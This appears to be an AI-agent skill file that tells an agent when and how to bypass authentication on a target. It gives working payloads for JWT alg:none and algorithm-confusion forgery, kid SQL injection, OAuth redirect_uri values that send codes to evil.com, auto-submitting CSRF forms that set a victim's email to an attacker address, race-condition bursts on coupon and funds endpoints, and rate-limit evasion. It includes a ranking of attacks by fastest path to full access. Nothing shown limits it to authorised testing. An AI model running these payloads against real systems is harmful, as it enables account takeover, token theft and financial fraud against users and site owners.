---
name: auth-bypass
author: Bulletdev
description: Authentication bypass techniques (JWT, OAuth, CSRF, session, race conditions, rate limiting) with validated bypass methods from AnarCry knowledge base.
---

# Authentication & Session Bypass

Covers JWT forgery, OAuth flow exploitation, CSRF, session fixation, authentication flow weaknesses, race conditions, and rate limit bypass. Use this skill when the target exposes login/register/reset endpoints, JWT tokens, OAuth flows, or session-based auth.

## When to Activate

- JWT token found in `Authorization: Bearer`, cookies, or URL parameters
- OAuth/OIDC endpoints detected (`/oauth/authorize`, `/oauth/token`, `/.well-known/openid-configuration`)
- Login, registration, or password reset endpoints discovered
- Session cookies observed without `SameSite` or anti-CSRF tokens
- Rate-limiting headers absent from auth endpoint responses
- Clerk publishable keys (`pk_test_`, `pk_live_`) found in frontend source

---

## 1. JWT Signature & Algorithm Bypass

**Reference:** `references/jwt_signature_bypass.md` (CWE-347, CRITICAL)

### JWT Detection Indicators

- `Authorization: Bearer <base64>.<base64>.<base64>` in requests
- `/.well-known/jwks.json` publicly accessible
- `kid`, `jku`, `jwk`, `x5u` present in JWT header
- Short or common HMAC secret (testable offline)

### JWT Attack Sequence

**Step 1 - Decode and inspect:**

```bash
echo "$JWT" | cut -d. -f1 | base64 -d 2>/dev/null
# Check alg, kid, jku, jwk fields
```

**Step 2 - alg:none attack (try all case variants):**

```python
import base64, json
def b64(o): return base64.urlsafe_b64encode(json.dumps(o, separators=(',',':')).encode()).rstrip(b'=').decode()
for alg in ["none", "None", "NONE", "nOnE"]:
    h = b64({"alg": alg, "typ": "JWT"})
    p = b64({"sub": "1", "role": "admin"})
    print(f"{h}.{p}.")
```

Send each variant to authenticated endpoints. If 200 with privileged data, confirmed.

**Step 3 - Algorithm confusion (RS256 to HS256):**

1. Fetch public key from `/.well-known/jwks.json` or TLS certificate
2. Sign token with HS256 using the RSA public key PEM as the HMAC secret
3. If the server trusts the `alg` header, it validates the HMAC with its own public key

```python
import hmac, hashlib
secret = open("public.pem", "rb").read()
sig = base64.urlsafe_b64encode(hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest()).rstrip(b'=').decode()
```

**Step 4 - kid injection:**

```text
{"alg":"HS256","kid":"../../../../dev/null"}      # sign with empty string
{"alg":"HS256","kid":"' UNION SELECT 'secret'-- -"}  # SQLi in kid
{"alg":"HS256","kid":"/etc/hostname"}              # known file content as key
```

**Step 5 - JWK/JKU injection:**

- Embed attacker-controlled RSA key in `jwk` header claim
- Set `jku` to attacker JWKS URL; monitor for server-side fetch (Collaborator/interactsh)

**Step 6 - HMAC brute force (weak secrets):**

```bash
hashcat -a 0 -m 16500 jwt.txt rockyou.txt
python3 jwt_tool.py $TOKEN -C -d jwt-secrets.txt
```

### Validation

- Confirm with 200 response containing authenticated/privileged data
- False positive: WAF/CDN rejects before backend; expired test token; endpoint requires no auth

---

## 2. OAuth 2.0 / OIDC Exploitation

**Reference:** `references/oauth_misconfiguration.md` (CWE-352, CRITICAL)

### OAuth Detection Indicators

- `state` parameter missing or static in authorization requests
- `redirect_uri` accepts variations (subdomain, path traversal, userinfo)
- `response_type=token` (implicit flow) enabled
- Authorization code reusable or not bound to PKCE
- `.well-known/openid-configuration` exposes permissive config

### OAuth Attack Sequence

**Step 1 - redirect_uri bypass (try all variants):**

```text
redirect_uri=https://target.com.evil.com/cb
redirect_uri=https://evil.com/cb
redirect_uri=https://target.com@evil.com/cb
redirect_uri=https://target.com/cb/../../evil
redirect_uri=https://target.com/cb?next=https://evil.com
redirect_uri=https://target.com%5c@evil.com/cb
redirect_uri=https://target.com:443@evil.com
redirect_uri=https://tаrget.com/cb              # IDN homograph (Cyrillic 'а')
```

**Step 2 - CSRF via missing state:**
Remove `state` from authorization URL. If the flow completes, login CSRF is possible:

```html
<form action="https://target.com/oauth/authorize" method="GET">
  <input name="client_id" value="app">
  <input name="redirect_uri" value="https://target.com/cb">
  <input name="response_type" value="code">
</form>
<script>document.forms[0].submit()</script>
```

**Step 3 - Token leakage via Referer:**
Check if callback page loads external resources (images, scripts, CDN). Authorization code in `?code=` leaks via Referer header to external servers.

**Step 4 - PKCE bypass:**
Send `code_verifier` that doesn't match `code_challenge`. If token endpoint accepts, PKCE is not enforced.

**Step 5 - Implicit flow token exposure:**
Request `response_type=token` - if the server returns access_token in URL fragment, it's exposed to history, Referer, and XSS.

**Step 6 - Open redirect chain:**
Find an open redirect on the trusted domain, then chain it as the redirect_uri to exfiltrate codes/tokens.

### Escalation Chains (from HackerOne reports)

- redirect_uri bypass + code theft = account takeover (Shopify #740989, 527 upvotes)
- Open redirect + OAuth = token theft (Uber #202781, 427 upvotes)
- Referer leakage from callback page = code theft (Rockstar #488269, 200 upvotes)
- SSO login bypasses 2FA requirement (Cloudflare #1593404)
- Email verification bypass at IdP = ATO on third parties (GitLab #922456, $3K)

---

## 3. CSRF (Cross-Site Request Forgery)

**Reference:** `references/csrf.md` (CWE-352, HIGH)

### CSRF Detection Indicators

- State-changing endpoints accept POST without anti-CSRF token
- No `SameSite` attribute on session cookies
- No `Origin`/`Referer` validation
- `_method` override accepted (DELETE/PUT via POST)

### Attack Variants

**Classic form CSRF:**

```html
<form action="https://target.com/api/email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

**JSON CSRF (text/plain enctype):**

```html
<form action="https://target.com/api/user" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","x":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```

**GET state-changing:**

```html
<img src="https://target.com/api/delete?id=123">
```

### Token Bypass Techniques

- Remove token entirely; submit without it
- Use token from different session (not session-bound)
- Submit empty token value
- Use token from a different endpoint
- Double-submit cookie with attacker-controlled subdomain cookie

---

## 4. Authentication Flow Weaknesses

**Reference:** `references/auth_flow.md` (CWE-287, CRITICAL)

### Tests to Run

**Account enumeration:**

```bash
# Compare responses for valid vs invalid user
curl -s -w '\n%{http_code} %{time_total}' -X POST "$TARGET/api/auth/login" \
  -H 'Content-Type: application/json' -d '{"email":"noexist@x.com","password":"Wrong!"}'
curl -s -w '\n%{http_code} %{time_total}' -X POST "$TARGET/api/auth/login" \
  -H 'Content-Type: application/json' -d '{"email":"known@x.com","password":"Wrong!"}'
# Different status, body, or timing = enumeration
```

**Session fixation:**

```bash
# Get pre-auth session, login with it, check if session ID changes
curl -c - "$TARGET/login"               # note session ID
curl -b 'SESSION=<pre-auth>' -X POST "$TARGET/login" -d '...'
# If session ID unchanged after login = session fixation
```

**Password reset token exposure:**

```bash
curl -X POST "$TARGET/api/forgot-password" -d '{"email":"test@x.com"}'
# If response body contains the reset token = critical exposure
```

---

## 5. Race Conditions

**Reference:** `references/race_condition.md` (CWE-362, HIGH)

### Race Detection Indicators

- Transactional endpoints (redeem coupon, transfer funds, apply discount)
- Single-use actions (vote, invite, password reset)
- Rate-limited endpoints (potential bypass via concurrent requests)

### Attack Technique

```bash
# Burst 10-20 concurrent requests to a single-use endpoint
for i in $(seq 1 20); do
  curl -s -o /dev/null -w '%{http_code}\n' -X POST "$TARGET/api/redeem" \
    -H 'Authorization: Bearer TOKEN' \
    -d '{"coupon":"DISCOUNT50"}' &
done
wait
```

**Analysis:**

- Multiple 200s with different response bodies = success duplication (confirmed)
- Same `X-RateLimit-Remaining` across burst = rate limit bypass
- Mix of 200 + 409/429 = TOCTOU window exists but partially guarded

For precision, use HTTP/2 single-packet attack (Turbo Intruder) to send all requests in one TCP packet, eliminating network jitter.

### High-Value Targets

- Coupon/voucher redemption
- Fund transfers and balance operations
- OTP/2FA verification (exhaust 4-6 digit codes)
- Invite/referral code usage
- Vote/like/follow actions

---

## 6. Rate Limit Bypass

**Reference:** `references/rate_limit_missing.md` (CWE-307, HIGH)

### Detection Test

```bash
for i in $(seq 1 30); do
  curl -s -o /dev/null -w '%{http_code} ' -X POST "$TARGET/api/auth/login" \
    -H 'Content-Type: application/json' \
    -d '{"email":"test@x.com","password":"Wrong!"}'
done
# No 429 response = no rate limiting
```

### Bypass Techniques When Rate Limiting Exists

- Rotate source IP via proxies
- Add `X-Forwarded-For`, `X-Real-IP`, `X-Originating-IP` with varying IPs
- Change case of endpoint path (`/Login` vs `/login`)
- Add meaningless query params (`/login?x=1`, `/login?x=2`)
- Use different HTTP methods if accepted (GET vs POST)
- Split payload across chunked transfer encoding
- Add blank bytes or null bytes to parameters

---

## 7. Clerk Authentication Misconfiguration

**Reference:** `references/clerk_misconfiguration.md` (CWE-200, HIGH)

### Detection

```bash
# Check for test keys in page source
curl -s "$TARGET" | grep -oP 'pk_test_[A-Za-z0-9]+'

# Check environment endpoint
curl -s "https://$CLERK_DOMAIN/v1/environment"
# Leaks: auth providers, MFA config, callback URLs, branding

# User enumeration via sign-in
curl -X POST "https://$CLERK_DOMAIN/v1/client/sign_ins" \
  -d '{"identifier":"victim@example.com"}'
# Different response for existing vs non-existing = enumeration
```

### Key Issues

- `pk_test_` in production: connects to dev environment with relaxed security
- `/v1/environment` exposes full auth configuration
- Sign-in endpoint allows user enumeration via response differences

---

## Validation Checklist

Before reporting any finding, confirm:

1. **JWT bypass:** 200 response with authenticated/privileged data, not just parsed token
2. **OAuth:** Authorization code or token actually reaches attacker-controlled URL
3. **CSRF:** Action executed (verify state change, not just form submission)
4. **Auth flow:** Enumeration confirmed by consistent timing/response difference across multiple tests
5. **Race condition:** Multiple successful executions verified (check balances, counts, database state)
6. **Rate limit:** At least 30 consecutive requests without 429/lockout

---

## Priority Order

When multiple auth vectors are available:

1. JWT alg:none / algorithm confusion (fastest path to full access)
2. OAuth redirect_uri bypass (account takeover without credentials)
3. Race conditions on transactional endpoints (immediate financial impact)
4. CSRF on password/email change (account takeover)
5. Rate limit bypass + brute force (requires wordlist, slower)
6. Session fixation / auth flow weaknesses (requires victim interaction)
